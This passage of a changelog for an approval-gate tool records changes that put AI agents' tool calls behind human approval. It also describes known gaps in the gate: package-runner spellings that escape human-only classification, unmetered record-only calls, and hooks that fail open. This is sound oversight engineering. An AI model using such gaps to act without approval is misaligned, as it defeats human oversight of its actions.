  `delegation-not-supported`, so every class resolves `manual` and no setting
  an author believes is in force is silently ignored. The block's relationships
  to the rest of the file (exact class keys, no `human-only` or `autonomous`
  class, the `max_autonomy` pin, the escalation floors, reviewer identities)
  are checked first and fail as `schema-invalid`. `policy check` notes a
  declared block; `policy diff` shows its paths. Cores before 0.4.2 refuse the
  key outright, so a template carries it only once the fleet runs 0.4.2.
- **The `model:` identity and `verdict_source: model` are reserved.**
  `model:<name>@<major>.<minor>.<patch>` parses in `delegation.reviewers` and
  nowhere else: grants, attestations, reviews and channel decisions still
  require `human:` and refuse it `actor-not-human`. `verdict_source: model` is
  registered for `audit.reviewed` and never written; the event schema refuses
  both at the write boundary. A `human:` id that begins with a reserved kind
  (`human:model:judge@0.3.0`) is not a person either: every human-only verb,
  the channel path and `--as` / `APPROVAL_HUMAN` refuse it with their existing
  `actor-not-human` (or exit 2 at the CLI), where before it was recorded as a
  human grant on a policy with no approver roster. The reserved kinds are one
  list, `RESERVED_IDENTITY_KINDS` in `src/core/identity.ts`.
- **Conformance.** `policy-resolution` 5.0.0 (six new vectors; a major,
  because a 4.0.0 implementation refuses `delegation: {}` and cannot produce
  `delegation-not-supported`) and `schema-validation` 3.3.0 (twenty-one new
  fixtures). No existing expectation moves. The SPEC amendment is proposed in the APRV-500 task, pending sign-off.

### Harnesses

- **The policy decides the tools a harness adapter does not know (APRV-499).**
  A tool call the adapter's own tables leave unclaimed (every MCP tool, Claude
  Code's `WebFetch` or `TodoWrite`, a Hermes `web_search`) used to be allowed as
  "not a gated tool" with no record. Two policy keys now decide it, so a new app
  is a policy line rather than a release. `tools` is an ordered list of
  `{match, class}`: `match` is a glob over the whole tool name with `*` as the
  only wildcard, `class` must be declared by `classes` (exactly or under a
  trailing `<prefix>.*` family), and the first match wins. The adapter's shell,
  file, read and pass-through tools and Hermes's hard-coded rule table keep
  precedence over every entry. `defaults.unmapped_tool` covers what no entry
  claims: `record` judges the call under `harness.tool.unmapped`, which resolves
  `autonomous` unless a `classes` rule says otherwise (allowed, with an
  `execution.started` carrying the new optional `payload.harness_tool` and the
  hash of `{tool, input}`), and `ask` resolves it `manual`. Absent, nothing
  changes. A malformed entry or an undeclared class fails the whole policy
  closed. `docs/claude-code-hook.md` and `docs/hermes-hook.md` carry the
  details, including the Claude Code matcher an MCP tool needs to reach the hook
  at all. The SPEC amendment is proposed in the APRV-499 task, pending sign-off.
  Upgrade order: every runtime (hook and daemon) must be on 0.4.2 before any
  policy template carries `tools` or `defaults.unmapped_tool`, because 0.4.1's
  closed policy schema refuses both keys and fails the whole policy to manual.
- **Behaviour change under a policy that does not load.** A tool the adapter does
  not know is now refused `hook-policy-unavailable` like every gated call, where
  it was allowed: the runtime cannot read the mapping, so it cannot know the tool
  is unmapped. The refusal now lists the first entries at fault and the repair.
- **Behaviour change under an unattested policy.** "Not a gated tool" is believed
  only of the attested policy: an edited or never-attested policy refuses an
  unknown tool `hook-gate-refused:policy-not-attested`, as it refuses `Bash`,
  so deleting a `tools` line or `unmapped_tool` on disk loosens nothing until a
  human attests the edit. Under an attested policy that declares neither key the
  answer is unchanged, at the cost of one policy read and one verified log read
  per such call. Under an open window, an unknown tool whose policy does not
  load or is not attested is recorded as `gate.bypassed` rather than run
  unrecorded.
- **Record-only starts are records, not actions.** A `harness.tool.unmapped`
  start written under `unmapped_tool: record` with no human grant is not
  charged to a global `daily_actions` budget and does not accrue to the loop
  floor; a granted one counts as before, including a spend whose grant is
  older than the 24 h window. The gate re-checks the named tool's
  class against the attested mapping before it writes such a start, and every
  start a mapped or unmapped call writes (including a grant's spend) carries
  `harness_tool`. A tool name the record cannot carry is refused `hook-io`
  (`tool-name-invalid`) before anything is appended.
- **Known property, not a fix: record-only calls are outside the global
  action budget.** Under `defaults.unmapped_tool: record`, every unmapped
  harness tool call (every MCP tool no `tools` entry claims, not only
  bookkeeping tools such as `TodoWrite`) is exempt from every global
  `daily_actions` budget and from the loop floor's streaks. Class-scoped
  `limits` on `harness.tool.unmapped` and every `daily_usd` budget still meter
  it. An operator who wants `daily_actions` as a backstop over such calls
  declares a class limit on `harness.tool.unmapped`, or maps the tools to
  classes of their own with `tools`.
- **`harness.tool.unmapped` is reserved to the harness hook.** A task envelope,
  `approval propose` or an HTTP registration declaring it is refused
  `envelope-invalid`, as is a token-minting `approval request` for it (the hook
  asks only as a harness request, which mints no token). `approval run` and
  `approval consume` refuse a grant under it (`harness-executed`), so a token a
  log already holds for the class cannot be spent, and a policy-path start of
  it without `harness_tool` is refused `not-granted`; nothing is appended in any
  case.
- **Conformance.** `policy-resolution` 4.0.0 (the `harness.tool.unmapped`
  default narrows the no-rule-matched rule for one class), `schema-validation`
  3.2.0 (six new fixtures), and a new `hook-tool-map` 1.0.0 suite.

### Upgrade order

- **Every runtime on 0.4.2 before any policy carries the new keys.** The
  policy schema is closed, so 0.4.1 and every earlier core refuse `tools`,
  `defaults.unmapped_tool` and `delegation` (even `delegation: {}`) as
  `schema-invalid` and fail the whole policy closed to all-`manual`. A
  template or control plane writes those keys only after every hook and
  daemon that reads the policy is pinned to 0.4.2. Emit `delegation: {}` or
  omit the key; a bare `delegation:` is `schema-invalid` on 0.4.2 too.
- Conformance at this release: `policy-resolution` 5.0.0 (4.0.0 from APRV-499,
  5.0.0 from APRV-500), `schema-validation` 3.3.0, and the new `hook-tool-map`
  1.0.0. `refusal-unions` stays 28.0.0: no refusal code was added.

## 0.4.1 — 2026-10-05

### Channels

- **A minimal Telegram card, chosen by the attested policy (APRV-489).**
  `channels.telegram.prompt.style: minimal` sends each approval as one short
  message in plain words: a bold headline the runtime computes from the class
  ("Your agent wants to …"), the payload's own words quoted from the bound
  bytes, any model or agent description labelled "not checked" below them, a
  deadline line ("Open for about 3 days. If you don't answer, your agent will
  not do this."), Approve and Deny, and the whole technical card, canonical
  rendering included, collapsed in the same message under "Full details".
  `channels.telegram.prompt.say` holds the operator's phrase per exact class
  name and the closed field set of an opaque payload. The box holds payload
  values only, verbatim; a cut value, a command cut short (with the
  classifier's count as a lower bound, "at least N commands") and a field
  left off are announced under it, and a command shown whole carries no count
  line. The operator's phrase is drawn only over an opaque payload: over a
  command, a file change or an email the runtime's own phrase wins. Anything the card cannot draw
  honestly gets the technical card (attestations, policy edits, truncated
  payloads, abnormal health facts, undeclared or unlisted payload keys,
  batches and digests, cards over 3800 characters, a card the Bot API
  refuses), and the decision record states what was shown in
  `payload.rendering` (an open field in this release). Style and `say` are
  read for each card, so a re-attested setting needs no restart. `technical` stays the default and its bytes are
  unchanged; review cards, their note prompt and checkpoint prompts are the
  same under both styles; `web` and `cli` ignore the key. SPEC §10.3 and §5.2
  are amended, signed off at log seq 84046 (`SPEC.md` sha256 `3b1de87a`).
  **Rollout order:** an older core refuses the new keys and fails the whole
  policy closed to all-`manual`, so a policy may carry them only once every
  daemon reading it runs this release.

- **A doubled review tap no longer loses the note prompt (APRV-492).** On a
  Telegram review card, a second OK (or a doubled second Deny) tapped while a
  `loved`/`disliked` note was still awaited asked for a second prompt and
  forgot the first before sending it; the relay licenses one prompt per grade
  tap and refused the second, so the reply to the prompt on screen recorded
  nothing. A tap that asks the same question (same verdict, grade and account)
  now sends nothing and leaves the prompt on screen live. A prompt for a
  different verdict on the same held grade (OK then a confirmed Deny, or a Deny
  corrected to OK) retires the old prompt before it is sent, as before: the
  relay refuses that send, and the old prompt must never record the verdict
  the human changed (PR #619 refutation B1). A prompt for the same verdict and
  a different grade retires the old one only after the new send succeeds, so
  a network failure leaves the old prompt live, and a reply to it records the
  grade that prompt names (accepted residual S2). A prompt that cannot be sent
  now says so on the card, with how to be asked again. The fields a recorded
  review carries are unchanged; what changed is which reply records one: the
  reply to the prompt on screen after a doubled tap, and, after a failed
  same-verdict replacement, the reply to the old prompt.

- **Supervised-retro review hardening (PR #614 refutation, APRV-480..483).**
  An attested policy that does not load is refused with the new audit code
  `policy-invalid` instead of reading as "no roster". `audit.sampled` now
  pins the attested policy its execution ran under (`payload.policy_sha256`,
  the latest attestation before the `execution.started`; required on new
  records, widened for old ones), and a review reads its roster only from bytes
  hashing to that pin; a class matching no rule there is refused
  `actor-not-approver`. New reviews carry `payload.verdict_source:
  "explicit"` (required), the follower's discriminator between an explicit and
  a pre-APRV-482 defaulted `ok`. On a Telegram card a held grade and an armed
  Deny belong to the account that tapped them, and another account's tap that
  would finish them is refused on the card; a lone grade is held only after the
  runtime answers `verdict-required`. The whole card is bounded to one
  message (summary cut at 400 characters, rows at 300, notice at 600, payload
  budget from the remaining headroom), and a card that cannot be offered is
  left for a terminal review with a coded `review-offer-failed` line instead
  of blocking the queue. A key declared by two tasks is refused. Conformance
  `schema-validation` 3.0.0 now names the missing property on every
  `required` error and pins each required review field separately.

- **A review is held to the class's approvers roster (APRV-483).**
  `reviewSample` resolves the sampled action's class (from its registration)
  under the policy and, where the winning rule names `approvers`, refuses any
  other reviewer with the new audit code `actor-not-approver`, using the
  gate's own `namesApprover` (now exported). It binds the CLI `--as` path and
  sender-mapped Telegram taps alike; a rule with no roster restricts nobody.
  The roster is read only from the attested policy bytes (the file a grant
  reads), so an unattested, edited, unreadable or `--policy`-substituted file
  is refused with the new audit code `policy-not-attested`, and a sample
  naming no class is refused rather than read as "no roster". Behavior
  change: a review by a person off a named roster no longer records, and a
  review now needs the policy attested (it needed none before).

- **A review verdict needs an explicit affirmative (APRV-482).** `reviewSample`
  no longer defaults `verdict` to `ok`; a review that names none is refused
  with the new audit code `verdict-required`, judged after the roster check so an
  off-roster reviewer hears `actor-not-approver` first. `approval
  audit review` gains `--ok` and requires exactly one of `--ok`/`--deny` (both
  is exit 2, neither is `verdict-required` exit 1, `--reaction` alone included).
  On a Telegram card a grade tapped with nothing armed is refused by the
  runtime and held on the card (`GRADE … HELD`), and the ✅ or second 🛑 that
  follows records it. Behavior change: scripts running a bare `approval audit
  review <seq>` must add `--ok`.

- **`audit.reviewed` names its sample, the execution and the verdict
  (APRV-481).** New reviews must carry `payload.subject_seq`,
  `payload.sampled_subject_hash` and `payload.verdict`; the write boundary
  refuses one without them, and `validate(..., { mode: "historical" })` reads
  older reviews unchanged (`audit_reviewed_record` joins `WIDENED_DEFS`).
  `payload.payload_hash` is written only when the surface showed the bytes
  whole, and `reviewSample` refuses a shown hash that is not the execution's
  binding with the new audit code `rendered-payload-mismatch`. The follower's
  field list lives in one place, `docs/cli-reference.md#the-review-record`.
  Conformance: `schema-validation` is 3.0.0 (existing expectations moved).
  Behavior change for anything that appends reviews by hand.

- **A Telegram review card shows the payload that ran (APRV-480).** Under
  supervised-retro the review is the individual approval, and the card showed a
  key and the agent's own summary of what it did. `ReviewCardFields` now
  carries `fullPayload` (hash-checked against the execution's binding, as a
  prompt's is) and `payload_hash`, and the card renders one of three payload
  regions whose heading says which: the bytes whole (`PAYLOAD — the bytes that
  ran, shown whole`), the hash only with the reason (nobody holds the bytes,
  they do not hash to the binding, or they exceed one card's 2000 escaped
  characters), or `none recorded`. Bytes are never shown in part. Behavior
  change: SPEC.md §10.3's "the card carries no payload region" is amended by
  this task, pending sign-off.

- **A relayed Telegram channel refuses a button it did not send (APRV-456).**
  With `--api-base` naming anything but the Bot API, or with the new
  `--no-stale-copy` flag (on `approval channel telegram listen`, `channel
  telegram webhook` and `approval up`), a decision tap whose nonce the listener
  is not holding is refused `nonce-not-issued` and is never carried to the gate
  by its action reference. Behind a relay anyone holding its token could put a
  card with forged text and a real pending action's reference in front of the
  approver, and APRV-196's earlier-copy fallback would have decided it on the
  approver's genuine tap. The refusal appends at most one
  `audit.decision_refused` and leaves the live card armed, and the restart
  banner stops promising that earlier copies still decide. The direct-bot shape
  is unchanged. `nonce-not-issued` joins `channel_decision_refusal_codes`, so
  `refusal-unions` is 28.0.0. Behavior change: a relayed listener (the Agent
  Village shape) no longer honours taps on cards sent before a restart.

### Harnesses

- **Every harness hook: a SIGTERM mid-wait withdraws the question, answers in
  that harness's own deny, and a grant after the harness gave up starts nothing
  (APRV-475).** `approval hook claude-code`, `cursor`, `codex`, `grok` and
  `muse` now drive their wait through the same yielding driver Hermes got in
  APRV-473, so a SIGTERM or SIGINT during the wait reaches the wait's handler
  within one poll. Before, the signal was held until the wait returned and then
  discarded with the wait's listener, so the hook answered whatever the wait
  reached, and a grant that landed meanwhile was recorded as `execution.started`
  for a call the harness had abandoned. The handler first prints the harness's
  ordinary deny under the `hook-interrupted` code, at that harness's deny exit
  code (the nested `hookSpecificOutput` deny at exit 0 for Claude Code, Codex
  and Muse, `{permission:"deny"}` at exit 0 for Cursor, `{decision:"deny"}` at
  exit 2 for Grok), then withdraws the question this invocation opened; Hermes
  now prints before withdrawing too, so a withdrawal waiting on the log's lock
  never delays the block. A short or failed write of the directive exits 2. A
  later grant is refused `request-withdrawn`; a grant that landed first is left
  unspent. The pause before every spend is the one APRV-473 added, shared by
  all six harnesses. Same poll cadence, same `--timeout`. A signal before the
  wait still takes the default disposition on these five (APRV-477); a signal
  while the spend waits for the log's lock is covered by APRV-478, below.
- **Every harness hook: a signal while the spend waits for the log's lock blocks
  instead of being dropped (APRV-478).** After the wait found a grant and passed
  its pause, the spend still waited for `events.jsonl.lock` synchronously (up
  to two seconds per attempt, behind the daemon or any other writer), so a
  SIGTERM in that stretch was held, the grant was recorded as
  `execution.started`, the allow was printed, and the signal was then discarded
  with the wait's listener; the same on all six harnesses. The wait for the
  lock now runs on the event loop: while another writer holds it the hook
  sleeps on a timer and tries every 20 ms, and the pause before the spend comes
  after that wait, immediately before the spend's one try at the lock. A signal
  during the wait gets the harness's `hook-interrupted` block, nothing is
  spent, and the grant stays standing for a retry to carry. The same applies to
  the unattended and autonomous charges and to an open window's `gate.bypassed`.
  What remains between the last pause and the record is the spend's own read
  and its single try at the lock; a try that loses the race goes back to
  waiting on the event loop until the same two-second bound, and a spend that
  still has no lock then denies with `append-failed` (`lock-timeout`). A budget
  refusal's `budget.exceeded` record gets the same retries. A command with
  several gated classes spends them one at a time, each behind its own pause,
  so a signal between two of them blocks with the earlier starts already
  recorded. The trade: the spend's read now sits between seeing the lock free
  and trying it, so a lock that is only ever free for gaps shorter than that
  read can run a CLI spend out of its bound (deny, the grant left for a retry)
  where the old synchronous wait got through. `approval serve`, the Codex
  bridge and in-process `commandHook` are unchanged: they drive the steps
  synchronously, have no event loop to wait on, and keep the writer's own
  synchronous wait exactly as before.
- **`approval hook hermes`: a SIGTERM mid-wait withdraws the question, and a
  grant after Hermes gave up starts nothing (APRV-473).** The CLI hook run was
  synchronous end to end, so a SIGTERM during the wait (Hermes's own hook
  timeout, a gateway shutdown) was held until the wait returned; a human who
  granted meanwhile got `execution.started` recorded for a call that never ran.
  The wait's pauses now run on the event loop, on the same cadence and inside
  the same 240 s window, so the signal reaches the wait's handler within one
  poll: it withdraws the question this invocation opened, prints the
  `hook-interrupted` block directive and exits 2, and a later grant is refused
  `request-withdrawn`. The hook also passes through a poll phase of the loop
  before every `execution.started` or `gate.bypassed` append, so a signal held
  through the stdin read blocks instead of spending. `approval serve` and the
  Codex bridge run the same steps synchronously, unchanged (the other CLI
  harnesses followed in APRV-475); serve already noticed a departed client at
  every poll and never spent a grant on its call.
- **`approval hook hermes`: a signal while the runtime is still loading no
  longer kills the hook silently (APRV-466).** The runtime's SIGTERM/SIGINT
  guard exists only once `dist/` has loaded, so a signal during that load
  (Hermes sends SIGTERM on its hook timeout and on gateway shutdown) took the
  default action: death with an empty stdout, which a stock Hermes reads as an
  allow. The `approval` bin now installs a guard in its first statements when
  argv names the Hermes hook. A signal it hears during the load gets the
  runtime's own `hook-interrupted` block directive, byte for byte, at exit 2; a
  signal held until the synchronous hook run returns ends the process with the
  verdict that run reached. The runtime raises a flag while its own guards are
  registered and the bin steps aside for it, so the two never both print. Every
  other verb and every other harness hook keeps the default disposition. What
  remains is Node's own bootstrap before the bin's first statement, which the
  gated image's `shell_hooks` patch is there to cover on Hermes's side
  (docs/hermes-hook.md, "Two layers against a signal").

### Log

- **A lock left by a writer that died holding it is taken back, and only from a
  holder that is provably gone (APRV-479).** `events.jsonl.lock` was never
  stolen, so a writer killed mid-append (a hook under SIGTERM with no listener,
  any verb under SIGKILL, a Hermes gateway restart) wedged every later writer on
  `append-failed` / `lock-timeout`, the daemon included, until a human removed
  the file. The lockfile now carries its holder's record (pid, host, boot, on
  Linux the pid and time namespaces and the process start time, when, which kind
  of holder, a nonce). A writer that has waited out its whole lock timeout
  judges the holder once, and only a regular file that parses strictly is
  judged: a FIFO, a link, an oversized or malformed lockfile is never opened in
  a way that can block or follow it, and is kept. The holder is gone only when
  it ran in the writer's own pid namespace and boot (Linux: `/proc` is this
  namespace's, the same boot id and pid-namespace inode, then `kill(pid, 0)`
  answering ESRCH with `/proc/<pid>` absent or a zombie, or a later start time
  under the same pid; macOS: the same hostname, boot readings within 60 s, and
  ESRCH); EPERM, another namespace or boot or host, and anything unreadable are
  live. An empty lockfile (an older version's) is taken once it is ten minutes
  old. The reclaim is two atomic steps and writes nothing else: an exclusive
  `link(2)` of the lock's path to `events.jsonl.lock.stale.<pid>.<created ms>`
  (one claimant per dead lockfile; a second reclaimer's link fails and it waits
  again), read back to prove it is the judged file, then a `rename(2)` of the
  writer's own complete lockfile over the lock's path, so the path is never
  empty. The writer appends the new audit-tier `audit.lock_reclaimed`
  (`system:log`; lockfile, reason `holder-dead` or `legacy-aged`, age, and the
  strictly parsed holder pid, kind and start of hold, nothing else from the
  file) as the first record under the lock it took, then removes the stale name.
  A lock beside a `log sync` snapshot or an absent log is kept. A lock from
  another container or boot is never taken automatically: the `lock-timeout`
  message names the pid and the new human-only verb `approval log unlock --pid
  <n|none>`, which refuses a pid that is not the lockfile's or a holder it sees
  running, takes the lock the same way, and records `audit.lock_reclaimed`
  with reason `operator-cleared` (a person's word, never recorded as proof;
  the schema binds that reason to a `human:` actor and no other) under the
  person's `human:` actor (classified `policy.core`, so the hook
  denies it to an agent, as spelled `approval log unlock`; package-runner and
  script spellings escape that classification for every human-only verb, which
  APRV-491 takes up). For the village: a Railway recreate gives the service
  a fresh filesystem, so the case this covers is the same-container restart, a
  hook SIGKILLed while its container stays up. A process with no listener for
  SIGTERM, SIGINT or SIGHUP gets one from just before it creates the lockfile
  until just after it removes it: the signal waits for the release and kills the
  process when the event loop next turns. `approval run` turns the loop between
  appending `execution.started` and spawning the command, so a stop request
  during that append ends the process before the command exists; a verb that
  waits synchronously after its append (`approval policy amend`'s prompt,
  `approval wait`, `approval codex bridge`'s human wait) drops the listener
  before it blocks, so a signal during the wait ends it at once (one that landed
  in the append's own milliseconds is lost there: Node shows a caught signal to
  JavaScript only when the event loop turns). The names the reclaim writes
  beside the lock are excluded from the tenant export. Hardening (round 4): a
  reclaimer writes its own `events.jsonl.lock.take.<pid>.<nonce>` before it
  claims and holds the signal guard from the claim on, and `approval log
  unlock` refuses while one is seen running; a reclaim is not made when its
  record could not be appended (a refused daemon id, a torn tail); a holder
  `created` more than a day before the log's last record or more than five
  minutes ahead is recorded as `null` with no age; an empty lockfile is taken
  only by a writer that watched it unchanged through its wait; `/proc` counts
  as this namespace's only when `/proc/self/status` `NSpid:` has one field; a
  claim refused EPERM names the lockfile's owner uid, and a directory at the
  stale name names `rm -r`. Schema change: the closed
  event enum gains `audit.lock_reclaimed` (thirty-five types; `schema-validation`
  vectors 3.1.0, a minor bump numbered above #614's 3.0.0 by the collision
  rule; `holder.created` may be `null`, and `age_ms` is absent exactly then). No append-error code is added. SPEC.md §8 and §11.1 hunks are pending
  the owner's sign-off. Behavior change for older writers: an empty lockfile an
  older version left is taken after ten minutes, and an older writer still
  holding one that long would lose it.

## 0.4.0 — 2026-10-04

Written on 2026-10-04 against `main` at `70979abe`, 239 non-merge commits after
`v0.3.0`. This is the Agent Village build. An agent behind `approval serve` can
declare and ask in one call (`approval propose`, open to a class through the new
per-class key `agent_may_request`) and record what it carried out (`approval
start`); `serve` listens on a unix socket (`--listen unix:<path>`) and runs hook
calls off its listener thread (APRV-427); `approval wait` refuses a task the log
never registered (APRV-428). The Hermes adapter classifies the tools it used to
wave through and blocks on every error path. A human decision gains a new
arrival: the `edgeos` sender channel over the authenticated `approval channel
relay` transport, beside the new Telegram webhook. Every log append and every
stored payload is fsynced before the verb reports ok; `execution.started` names
the attested policy it ran under (`policy_sha256`); `approval serve` and the
Telegram webhook stamp the daemon id on what they write; a refused Telegram tap
no longer kills the live prompt; and `approval policy attest --bootstrap` gives
a hosted tenant with no shell its first policy. Additive at the package boundary
apart from the behavior changes listed last, so this is a minor bump. The tag,
its push and the Trusted Publishing run are gated `release.publish` acts
(APRV-453).

### The agent surface and `approval serve`

- **`approval serve`, the agent-facing surface over HTTP (APRV-421).** A
  foreground HTTP server for a harness that has no local log and no local
  policy: a sandboxed tenant whose daemon runs elsewhere, one process per
  tenant. It publishes the same registry-derived catalog as `approval mcp
  serve` (human-only verbs absent, `--as` stripped, identity fixed at launch,
  refusals returned as results) and adds the three routes the MCP transport
  withheld: `POST /hook/<harness>` takes the harness envelope as its body and
  answers the verdict the stdin form prints; `GET /log/follow` pages the
  verified log by an exclusive `(seq, hash)` cursor with SPEC §8's subscription
  semantics; `GET /export` returns the store as an archive, taken under the
  append lock. Two bearer credentials come from the launch environment.
  `APPROVAL_SERVE_AGENT_TOKEN` opens an allowlist (`instructions`,
  `hook_classify`, `request`, `wait`, `withdraw`, and since APRV-445 `propose`
  and `start`); `APPROVAL_SERVE_TENANT_TOKEN` opens follow, export, status and
  every other published verb, so the agent credential never reads the log it is
  judged by. Store roots are pinned, every path flag is confined, and the
  listener binds loopback unless `--allow-non-loopback` says otherwise. It is a
  transport: every verdict comes from the function the CLI dispatches to.
- **An agent can declare and ask in one call, with the payload inline
  (APRV-445).** `approval propose --class <c> --key <k> --summary <s>
  --payload-json <json>` registers a one-action envelope and requests it,
  for a requester with no file on the gate's machine (an agent behind
  `approval serve`, which refuses every path flag). The class must be an exact
  key of the policy's `classes`, opened to agents with the new per-class key
  `agent_may_request: true` on itself or on a declared `<prefix>.*` family;
  anything else refuses the new code `class-not-agent-requestable` and registers
  nothing. The task id is derived from the actor, class and key, so a retry with
  the same bytes appends nothing (`idempotent: true`). `approval start <task>
  --action <k> --payload-json <json>` records the `execution.started` for a
  proposed action its requester carries out, requester-only and bound to the
  proposed bytes, through the existing harness-grant and policy-start paths.
  Both are on the serve agent surface. `policy check` reports `agentRequest`,
  and `policy amend`'s diff reports a change in it. Payloads over 256 KiB refuse
  `payload-too-large` (exit 2).
- **Proposals after review (APRV-445).** `approval wait` reports what a request
  still authorizes: a grant whose window lapsed is `expired` (exit 3), and a
  grant or pending request pinned to a re-attested policy is `void`, a new exit
  code 7 meaning "ask again". `propose` re-files in exactly those cases instead
  of answering a dead grant idempotently, and answers `state: executed` after
  `start`. New refusals `task-is-proposal`, `task-not-proposal` and
  `key-class-mismatch` (the key must begin with `<class>:`); key and summary
  caps; lone surrogates and non-finite numbers are usage errors. Proposals are
  never collapsed, superseded or ordered as stale by the Telegram channel.
- **Proposals after the recheck (APRV-445).** `wait` voids a grant only where
  its spend enforces `policy-drift` (harness grants, every proposal): a token
  grant `approval run` still spends after a re-attest reads `granted`. `propose`
  re-checks its decision inside the append, so concurrent identical proposals on
  a void key withdraw it once and ask once, and a stale caller cannot ask again
  over a fresh grant. `wait` reports `executed` for a policy-path start after a
  withdrawal; key ids must be printable; the muse registration route refuses
  `propose:` ids. `propose` ends a lost race with the new refusal `contended`
  instead of `already-decided`.
- **`start` never turns a human's no into a policy start (APRV-445, security
  pass).** On the policy path, a proposal's start now refuses `not-granted` when
  the key has a pending or granted request (re-checked inside the append), when
  its latest request was rejected or revoked under the policy in force, and when
  the class is `supervised-live` and the draw selects the bytes. Before this a
  selected live proposal that a human rejected, or that the agent withdrew or
  let expire, could start with `authorization: policy` and no grant. An
  unselected live proposal still starts on the policy path.
- **`approval wait --timeout 0` reads the current state and never sleeps
  (APRV-445),** so a poller through `approval serve`, which runs every call
  through one queue, no longer holds the tenant's hook traffic for the length of
  a wait.
- **`approval wait` refuses a task the log never registered (APRV-428).** It
  used to answer `granted` with no actions. It now refuses `not-registered`
  (exit 1). A registered task with no requests, or with every grant already
  spent, answers `nothing-to-wait-for` (exit 0), and `granted` means an unspent
  grant exists, with byte-identical output. The refusal passes through
  `approval serve` unchanged, and the agent-facing text no longer reads a
  `wait` exit 0 as a grant.
- **`approval serve --listen unix:<path>` (APRV-445),** also
  `APPROVAL_SERVE_LISTEN`: a unix-domain socket, opened 0666 in a directory the
  serving uid must own (the directory is the access control). A stale socket is
  replaced, a live one or a non-socket file is refused. The socket refuses an
  other-writable directory and only unlinks a socket a connect proves dead.
- **One waiting hook no longer stalls the tenant's facade (APRV-427).** `approval
  serve` runs hook calls on a bounded pool of worker threads (`--hook-threads`,
  default 16; `--hook-queue`, default 64) that hold the per-store lock only
  while they append and release it during the poll, so verbs, `/status`,
  `/log/follow` and `/export` answer while a hook waits on a human. Past the
  pool a call is refused `serve-hook-saturated` (HTTP 503, a hook-dialect block,
  nothing appended), with the harness-cap budget charged from the call's
  arrival. A torn-tail read in the poll is read again; a caller that
  disconnects stops without spending; shutdown cancels before it destroys; the
  store lock is keyed by the log directory's realpath.

### Gate and guard

- **A grant over a script binds the script's bytes (APRV-401).** The `approval
  run` payload now carries the script's argv index, absolute path, byte count
  and SHA-256 inside the hashed value, when the argv is a known interpreter
  followed by a path operand or a path at `argv[0]` with a shebang behind it. A
  script edited between the declaration and the run hashes differently and
  takes the existing `payload-mismatch` refusal, before the append and before
  the child. The key is omitted when the argv names no script, so every earlier
  record and declaration still verifies. New verb `approval payload run`
  produces those bytes or their hash for the requester; it is withheld from the
  MCP and HTTP surfaces, because the path it digests is a command word no
  transport guard confines. No new refusal code, event type or schema.
  `docs/run-payload-binding.md` carries the SPEC §6.2 hunk for a human to
  apply.
- **A workspace write is checked against the disk, and some of them are now
  questions (APRV-402).** `files.write.workspace` used to be decided on the
  command text alone, so a relative destination was the workspace whatever a
  symlink on the way to it pointed at. The hook now resolves each destination
  through its nearest existing ancestor, the same walk the delete and read
  rules have used since APRV-267 and APRV-347, and tightens to
  `files.delete.out_of_scope` with the rule string `write-out-of-scope-resolved`
  when the result lands outside the working directory and every scratch root.
  **What a live session will feel:** any `cp`, `mv`, `tee`, `mkdir`, `ln`,
  `chmod`, `truncate` or `rmdir`, and any packaging write (`tar -x -C`,
  `tar -c -f`, `gunzip`, `base64 -o`, `openssl dgst -out`,
  `npm pack --pack-destination`), whose destination resolves outside those
  roots now routes to a human instead of running. That includes an ABSOLUTE
  destination inside another checkout, which was previously autonomous, and it
  includes a destination that is under the temp root only through a symlink.
  The pass can only ever narrow, no new class is minted, and the pure
  classifier is unchanged. `rm` of a relative path in the workspace and a shell
  redirect into one still answer from the text.
- **The read-only packaging and archive tools classify (APRV-397).** A
  package-manager version probe, `npm pack`, `npm init`, `tar`, `gunzip`,
  `base64` and the `openssl` digests are classified instead of refused: each
  reads what it names or writes into a destination it names, and a destination
  outside the workspace and the scratch roots answers
  `files.delete.out_of_scope` with the path bound. `git tag` with a listing
  flag reads; every creation, deletion, force-move, signature, bare name and
  unrecognised flag stays `release.publish` where APRV-305 put it. Conformance
  `command-class` 1.4.0.
- **A quoted sentence that opens with a protected path is prose (APRV-409).** A
  positional word whose protected match comes entirely from a whitespace-free
  head is skipped by the positional scan, so a task acceptance criterion that
  begins with a workflow path classifies `files.write.workspace` instead of
  `policy.edit.ci`. Redirection targets, apply-patch, the protected-path guard
  and the hook's file-tool pass are untouched. Conformance `command-class`
  1.5.0.
- **A decision that lands after the hook's retry grace authorizes nothing
  (APRV-410).** The abandoned-question sweep now also runs on the hook's
  autonomous path, from the verified read that call already makes, so the
  asking actor's next tool call of any class takes back a question nobody
  holds. A granted request whose decision is later than the request plus the
  hook's wait and grace no longer carries to a retry, which asks again. The
  `hook-timeout` deny text and `docs/claude-code-hook.md` say who withdraws and
  why nobody else may. A distinct refusal at the decision surface for a
  past-grace tap is still open (APRV-410 AC2).
- **The harness's own ceiling bounds the question (APRV-423).** The hook states
  the harness ceiling (`--harness-cap`; Hermes assumes 30 s unless stated,
  clamped at its 300 s maximum) and records it as `harness_cap_ms` on
  `approval.requested`. One derivation judges every lapse against the policy
  TTL or the cap less a 60 s margin, whichever is shorter, so the gate, the
  sweep, the carry lookup, the queue and the channels agree that a request
  expires before the harness kills the hook that asked. The hook's own wait is
  clamped to what the ceiling leaves; a cap with no room for a human is denied
  `hook-harness-cap-too-short`; `approval serve` gains `--hook-harness-cap`.
  Conformance `schema-validation` 2.8.0.

### Harnesses

- **`approval hook hermes`, the Nous Research Hermes Agent adapter (APRV-398,
  corrected against a live probe in APRV-415).** The sixth harness, and the first
  since Claude Code whose hook is a **gate rather than a backstop** — measured, not
  documented: on Hermes `main` at `118984d7` a per-entry `fail_closed: true`
  BLOCKED an armed hook crash, armed garbage output and an armed hang (at the 300s
  per-entry cap), three of three. Its default is `false`, it does not cover a hook
  that exits non-zero printing nothing (which is why this adapter's deny exits 2,
  blocking unconditionally), and **there is a version floor**: `v0.21.3` (build
  2026.9.14) does not know the key and fails open silently, both builds report the
  same semver, and `hermes hooks list` shows no flag either way, so
  `core/harness-version.ts` compares the build date and the upstream commit and
  `approval doctor`'s `harness-version-unverified` row fails below the floor. Its
  event names are its own (`pre_tool_call`, `post_tool_call`), its verdict is a
  third dialect (`{action,message}` at exit 2 for a deny; **`{}`** at 0 for an
  allow, because Hermes has no allow directive), and `execute_code` is refused
  outright with a new code `hook-hermes-execute-code-unbound`: it carries a program
  and no path, no argv and no working directory, and its kernel can call the other
  tools in-process where the hook may not see them. It is also the first harness
